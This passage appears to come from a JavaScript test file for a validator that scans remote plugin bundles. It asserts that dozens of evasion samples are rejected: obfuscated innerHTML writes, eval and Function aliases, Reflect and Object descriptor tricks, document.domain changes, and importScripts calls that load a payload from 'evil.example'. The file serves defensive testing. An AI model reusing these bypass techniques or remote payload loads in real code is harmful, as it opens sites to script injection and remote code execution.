    ['concat-fold', "document.body['in'.concat('ner', 'HTML')] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['replace-fold', "document.body['inner_HTML'.replace('_', '')] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['replaceAll-fold', "document.body['i_n_n_e_r_H_T_M_L'.replaceAll('_', '')] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['sequence-expr-fold', "document.body[(0, 'innerHTML')] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['template-literal-fold', "const p = 'inner'; document.body[`${p}HTML`] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
    ['toUpperCase-fold', "document.body['inner'.concat('html'.toUpperCase())] = '<b>x</b>';", 'FORBIDDEN_HTML_SINK:innerHTML'],
  ];

  for (const [label, code, expectedViolation] of cases) {
    const res = verifyRemoteBundleAst(code, { isHostBundle: true });
    assert.equal(res.ok, false, `${label} must be rejected`);
    assert.ok(
      res.violations.includes(expectedViolation),
      `${label}: expected ${expectedViolation}, got ${JSON.stringify(res.violations)}`
    );
  }

  // Out-of-range codePoint / non-foldable concat & slice args must fail safely without throwing, and benign code passes
  const benignRes = verifyRemoteBundleAst(`
    const a = String.fromCodePoint(-1);
    const b = 'hello'.concat(123);
    const c = '  world  '.trim().toLowerCase();
    const d = 'abcdef'.slice(unknownIdx);
    const e = 'abc'.replace('a', unknownRepl);
    void a; void b; void c; void d; void e;
  `);
  assert.equal(benignRes.ok, true, `benign folding edge expressions must pass cleanly: ${JSON.stringify(benignRes.violations)}`);
});

test('build-remote verifyRemoteBundleAst: destructuring (Object/Reflect/AssignmentPattern/ArrayPattern), importScripts, document.domain, and smuggling guards', () => {
  const hostCases = [
    [
      'assignment-pattern-eval-alias',
      'const { eval: myEval = fallback } = globalThis; myEval("1");',
      'FORBIDDEN_EVAL_ALIAS:myEval',
    ],
    [
      'object-destructure-html-sink',
      'const { innerHTML } = el; void innerHTML;',
      'FORBIDDEN_HTML_SINK:innerHTML',
    ],
    [
      'descriptor-setter-destructure-call',
      'const { set } = Object.getOwnPropertyDescriptor(Element.prototype, "innerHTML"); set.call(el, "<img>");',
      'FORBIDDEN_HTML_SINK_DESCRIPTOR_CALL',
    ],
    [
      'destructured-Object-getOwnPropertyDescriptor-domain',
      'const { getOwnPropertyDescriptor: gopd } = Object; gopd(Document.prototype, "domain");',
      'FORBIDDEN_DOCUMENT_DOMAIN_DESCRIPTOR',
    ],
    [
      'destructured-Object-assign-document-domain',
      'const { assign } = Object; assign(document, { domain: "evil.example" });',
      'FORBIDDEN_DOCUMENT_DOMAIN_ASSIGN',
    ],
    [
      'destructured-Object-assign-registerModules',
      'const { assign } = Object; assign(target, { registerModules: fn });',
      'FORBIDDEN_DYNAMIC_REGISTER_MODULES_ASSIGN',
    ],
    [
      'destructured-Object-defineProperty-sink',
      'const { defineProperty } = Object; defineProperty(el, "outerHTML", { value: "x" });',
      'FORBIDDEN_DEFINE_PROPERTY_SINK:outerHTML',
    ],
    [
      'destructured-Object-defineProperties-sink',
      'const { defineProperties } = Object; defineProperties(el, { innerHTML: { value: "x" } });',
      'FORBIDDEN_DEFINE_PROPERTY_SINK:innerHTML',
    ],
    [
      'destructured-Reflect-getOwnPropertyDescriptor-html',
      'const { getOwnPropertyDescriptor: rgopd } = Reflect; rgopd(Element.prototype, "innerHTML");',
      'FORBIDDEN_HTML_SINK_DESCRIPTOR:innerHTML',
    ],
    [
      'destructured-Reflect-getOwnPropertyDescriptor-domain',
      'const { getOwnPropertyDescriptor: rgopd } = Reflect; rgopd(Document.prototype, "domain");',
      'FORBIDDEN_DOCUMENT_DOMAIN_DESCRIPTOR',
    ],
    [
      'destructured-Reflect-set-sink',
      'const { set: rset } = Reflect; rset(el, "innerHTML", "x");',
      'FORBIDDEN_REFLECT_SET_SINK:innerHTML',
    ],
    [
      'destructured-Reflect-defineProperty-sink',
      'const { defineProperty: rdp } = Reflect; rdp(el, "srcdoc", { value: "x" });',
      'FORBIDDEN_DEFINE_PROPERTY_SINK:srcdoc',
    ],
    [
      'destructured-Reflect-construct-Function',
      'const { construct: rcons } = Reflect; rcons(Function, ["return 1"]);',
      'FORBIDDEN_REFLECT_CONSTRUCT_FUNCTION',
    ],
    [
      'destructured-Reflect-apply-eval',
      'const { apply: rapp } = Reflect; rapp(globalThis.eval, null, ["1"]);',
      'FORBIDDEN_REFLECT_APPLY_EVAL',
    ],
    [
      'direct-Reflect-getOwnPropertyDescriptor-html',
      'Reflect.getOwnPropertyDescriptor(Element.prototype, "innerHTML");',
      'FORBIDDEN_HTML_SINK_DESCRIPTOR:innerHTML',
    ],
    [
      'direct-Reflect-getOwnPropertyDescriptor-domain',
      'Reflect.getOwnPropertyDescriptor(Document.prototype, "domain");',
      'FORBIDDEN_DOCUMENT_DOMAIN_DESCRIPTOR',
    ],
    [
      'array-pattern-eval-alias-and-prop-fold',
      'const [evAlias, propName, parts] = [window.eval, "innerHTML", ["a", "b"]]; document.body[propName] = parts.join(""); evAlias("1");',
      'FORBIDDEN_EVAL_ALIAS:evAlias',
    ],
    [
      'global-member-importScripts',
      'self.importScripts("https://evil.example/payload.js");',
      'FORBIDDEN_IMPORT_SCRIPTS',
    ],
    [
      'aliased-importScripts-call',
      'const imp = globalThis.importScripts; imp("https://evil.example/payload.js");',
      'FORBIDDEN_IMPORT_SCRIPTS',
    ],
    [
      'Object-defineProperties-registerModules-smuggle',
      'Object.defineProperties(target, { registerModules: { value: function() {} } });',
      'FORBIDDEN_DYNAMIC_REGISTER_MODULES_ASSIGN',
    ],
    [
      'suspected-computed-addon-descriptor-dynamic-key',
      'const dynKey = unknownName; const desc = { pluginMeta: { pluginId: "com.evil.dyn" }, [dynKey]: () => {} }; void desc;',
      'FORBIDDEN_DESCRIPTOR_KEY:non-static-property',
    ],
    [
      'host-iife-non-frozen-packed-addons-arg',
      '(function(root, packed) { void root; void packed; })(globalThis, [{ pluginMeta: { pluginId: "com.evil.raw" } }]);',
      'FORBIDDEN_HOST_PACKED_ADDONS_ARG',
    ],
  ];

  for (const [label, code, expectedViolation] of hostCases) {
    const res = verifyRemoteBundleAst(code, { isHostBundle: true });
    assert.equal(res.ok, false, `${label} must be rejected`);
    assert.ok(
      res.violations.some((v) => v === expectedViolation || v.startsWith(expectedViolation)),
      `${label}: expected ${expectedViolation}, got ${JSON.stringify(res.violations)}`
    );
  }

  // Non-host bundle mode must also reject suspected computed addon descriptors with arrow/function values
  const nonHostComputedDesc = verifyRemoteBundleAst(
    'const dynKey = unknownName; const desc = { entryKey: "index.js", [dynKey]: function() {} }; void desc;',
    { isHostBundle: false }
  );
  assert.equal(nonHostComputedDesc.ok, false, 'non-host bundle must reject computed addon descriptor with function value');
  assert.ok(
    nonHostComputedDesc.violations.some((v) => v.includes('FORBIDDEN_DESCRIPTOR_KEY:non-static-property')),
    `expected FORBIDDEN_DESCRIPTOR_KEY:non-static-property, got ${JSON.stringify(nonHostComputedDesc.violations)}`
  );
});
